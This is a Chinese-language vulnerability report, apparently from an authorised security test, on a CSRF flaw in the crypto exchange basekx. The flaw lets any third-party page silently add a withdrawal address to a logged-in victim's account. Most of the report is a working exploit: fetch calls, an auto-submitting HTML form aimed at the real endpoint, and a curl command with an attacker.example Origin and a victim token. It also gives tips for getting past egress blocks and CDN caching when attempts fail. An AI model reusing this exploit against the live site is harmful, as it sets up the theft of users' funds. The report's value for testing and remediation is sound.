# basekx（www.basekx.com）跨站已认证写入 / CSRF —— 可跨站新增提币地址

## 一、结论

任意第三方页面（实测位于 http://127.0.0.1:18135 / :18136，与 basekx 毫无关系）都能在受害者已登录 basekx 的前提下，
代其发起**已认证写操作**，且：

- 纯 HTML 表单（无 JS、无自定义头、无预检）即可完成写入；
- 提币地址新增端点无任何二次验证（无旧口令 / 邮箱码 / GA），写入即落库；
- 因此可静默为受害者添加**验证者控制的提币地址**，是账号资金接管的前置步骤（配合提币流程即造成资金损失）。

## 二、前置条件

1. 受害者已在 www.basekx.com 登录，浏览器内存在 `token` Cookie：
   `domain=.basekx.com; path=/; Secure; SameSite=None;`（**非 HttpOnly**）
   —— 由前端 bundle 的 `setSharedCookie` 在登录后写入：
   `token=${e}; path=/; domain=${主域}; secure; SameSite=None;`
   `SameSite=None` 是跨站请求能自动携带凭据的关键前提。
2. 验证者页面可位于任意 Origin（无需同源、无需能读响应）。
3. 验证者页面无 CSP 限制（表单提交天然不受 CORS 约束，所以第 3 步连 CORS 都不需要）。

## 三、复现

### 步骤 0：先确认 Cookie 属性（决定服务端 CORS 是否还有意义）

登录后看 `Set-Cookie` / 前端 `setSharedCookie` 的实参，确认是 `SameSite=None; Secure;` 且非 HttpOnly。
若真实登录 Cookie 为 HttpOnly 或 SameSite=Lax/Strict，则跨站不携带凭据，本条结论不成立（见第七节证伪条件）。

### 步骤 1：预检对任意 Origin 放行（CORS 不构成阻断）

```
OPTIONS /pro/u/withdraw/address/add HTTP/1.1
Host: www.basekx.com
Origin: http://127.0.0.1:18135
Access-Control-Request-Method: POST
Access-Control-Request-Headers: content-type,version,platform,tenantid
```

响应：

```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: http://127.0.0.1:18135
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type, version, platform, tenantid
```

ACAO 逐字回显 + ACAC:true + 放行业务自定义头 `version`，说明跨站带凭据 fetch 不会被浏览器拦在预检。

### 步骤 2：浏览器级跨站 fetch（带受害者 Cookie，自建源页面）

页面位于 `http://127.0.0.1:18135`，先由测试脚本注入受害者 Cookie
（`token=<JWT>; domain=.basekx.com; path=/; Secure; SameSite=None`），然后：

```js
// ① 会话自证
await fetch('https://www.basekx.com/uc/u/user/infos', {credentials:'include'});
// 200, 830B, {"code":0,...,"id":"<uid>"}

// ② 业务层可达性（amount 固定 0，不产生资金动作）
await fetch('https://www.basekx.com/pro/u/wallet/transfer', {
  method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json', version:'3.1.2', platform:'web', tenantId:'1'},
  body:'{"amount":0,"coin":"USDT","fromWalletType":"spot","toWalletType":"contract"}'
});
// 200, 36B, {"code":-1,"msg":"余额不足","data":null}   ← 业务层错误，不是 33B/25B 的登录失效

// ③ 真正的写：新增提币地址
await fetch('https://www.basekx.com/pro/u/withdraw/address/add', {
  method:'POST', credentials:'include',
  headers:{'Content-Type':'application/x-www-form-urlencoded', version:'3.1.2'},
  body:'name=probeXcsrf&coinType=USDT&coinWallet=TXYZinvalidX&chain=TRC20&memo='
});
// 200, 38B, {"code":0,"msg":"success","data":true}

// ④ 回读
await fetch('https://www.basekx.com/pro/u/withdraw/address/list', {credentials:'include'});
// 出现 {"id":722,"name":"probeXcsrf"}
```

响应头同时为 `ACAO: http://127.0.0.1:18135` + `ACAC: true`（虽然表单 CSRF 并不需要这些头）。

### 步骤 3：纯 HTML 表单 CSRF（最强证明：无 JS、无自定义头、无预检）

`http://127.0.0.1:18136` 页面：

```html
<form method="POST" action="https://www.basekx.com/pro/u/withdraw/address/add" target="sink">
  <input name="name"      value="probeXform">
  <input name="coinType"  value="USDT">
  <input name="coinWallet" value="TXYZinvalidXf">
  <input name="chain"     value="TRC20">
  <input name="memo">
</form>
<iframe name="sink"></iframe>
<script>document.forms[0].submit();</script>
```

结果：`200`，`{"code":0,"msg":"success","data":true}`，`address/list` 新增 `id=724 name=probeXform`；
网络中只有一条 POST，**没有 OPTIONS 预检**——因为跨站表单是简单请求，而该端点不强制 `version` 自定义头。

curl 等价（Origin 可任意）：

```
curl -sS --noproxy '*' \
  -H 'Origin: https://attacker.example' \
  -b 'token=<受害���JWT>' \
  --data 'name=probeXcurl&coinType=USDT&coinWallet=TXYZinvalidXc&chain=TRC20&memo=' \
  'https://www.basekx.com/pro/u/withdraw/address/add'
# 200/38B {"code":0,"msg":"success","data":true} → 落库 id=723
```

### 步骤 4：阴性对照（必做）

同一跨站页面、同一批请求，**不注入 Cookie**：全部返回 `200/25B {"msg":"登录失效","code":403}`
→ 证明写入完全依赖受害者会话，不是匿名可写。

### 步骤 5：清理

```
POST /pro/u/withdraw/address/remove      (form: ids=722 / ids=723 / ids=724)
→ {"code":0,"msg":"success","data":true}
GET  /pro/u/withdraw/address/list        → 恢复原有条目
GET  /futures/fapi/user/v1/position/init-leverage?symbol=btc_usdt → {"initLeverage":100}（未被改动）
```

## 四、判据

1. 预检对任意 Origin 逐字回显 ACAO 且 ACAC:true（服务端层）——但这不是必需的，最强判据是第 3 步。
2. **裸表单 POST 返回 code:0 且回读 list 出现新条目** = CSRF 成立。
3. 阴性对照（无 Cookie）必须返回登录失效，否则性质变为"匿名可写"。
4. 新增提币地址无旧口令/邮箱码/GA 二次验证（本环境另条事实已独立确认），故写入无需受害者交互即可完成。

## 五、影响

攻击者可诱导受害者访问任意页面（广告/水坑/IM 链接），静默：
- 新增一个由攻击者控制的提币地址；
- 其他写端点同理可打（实测 `/pro/u/wallet/transfer`、`/futures/.../adjust-leverage` 均到达业务层）。
配合提币流程（若提币仅校验地址簿/白名单）即形成资金接管链条。评 critical。

## 六、失败时的常见原因

- 全程走记录代理 / 系统代理：预检响应头被剥离或 Origin 被改写 → 假阴性。必须 `--noproxy '*'`，浏览器要剥离 `HTTP(S)_PROXY`（这会破坏 CORS 预检，是这类测试最典型的踩坑）。
- 目标按域名被出口拦截：改 `--resolve www.basekx.com:443:<源站IP>` 或 `-H 'Host: www.basekx.com'` 打源站/CDN 分发域。
- 拿到 33B/25B「登录失效」：Cookie 未被注入到正确域（必须是 `.basekx.com`），或 Cookie 已过期/JWT 失效。
- 回读 list 为空但返回 code:0：可能命中 CDN 缓存（加唯一 query `?cb=<rand>`，或在 path 后加 `;.css` 之外的随机串）。
- 只有预检通过但写失败：检查后端是否真的读 Cookie（部分接口只认 `Authorization` 头）——此时改用同源 XSS 或降级为 CORS 读取类结论。

## 七、证伪条件

满足任一项则本结论不成立：
- 真实登录 Cookie 为 HttpOnly 或 SameSite=Lax/Strict（跨站不携带）；
- 预检不回显 ACAO 或不放行 ACAC（仅阻断其 fetch 路径，裸表单路径仍可能成立）;
- 无 Cookie 的对照请求也能写入（则属未授权访问，不是 CSRF）。

## 八、关联

- 同目标 CORS 配置层与 CDN 缓存投毒：知识库条目 id=15033（`basekx-api-gateway-cors-reflect-any-origin-acac-vary-cache-p`）——本条在其基础上完成端到端跨站写入取证。
- 新增提币地址无二次验证：见本案 fact#7061（无旧口令/邮箱码/GA），与本条组合即为资金接管前置。